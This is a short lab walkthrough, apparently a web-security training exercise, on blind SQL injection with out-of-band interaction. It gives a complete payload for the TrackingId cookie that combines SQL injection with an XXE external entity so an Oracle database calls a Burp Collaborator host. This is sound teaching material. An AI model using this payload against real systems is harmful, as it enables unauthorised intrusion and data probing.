1. Visit the front page of the shop, and use Burp Suite to intercept and modify the request containing the `TrackingId` cookie.
2. Modify the `TrackingId` cookie, changing it to a payload that will trigger an interaction with the Collaborator server. For example, you can combine SQL injection with basic XXE techniques as follows:
    
    `TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--`
1. Right-click and select "Insert Collaborator payload" to insert a Burp Collaborator subdomain where indicated in the modified `TrackingId` cookie.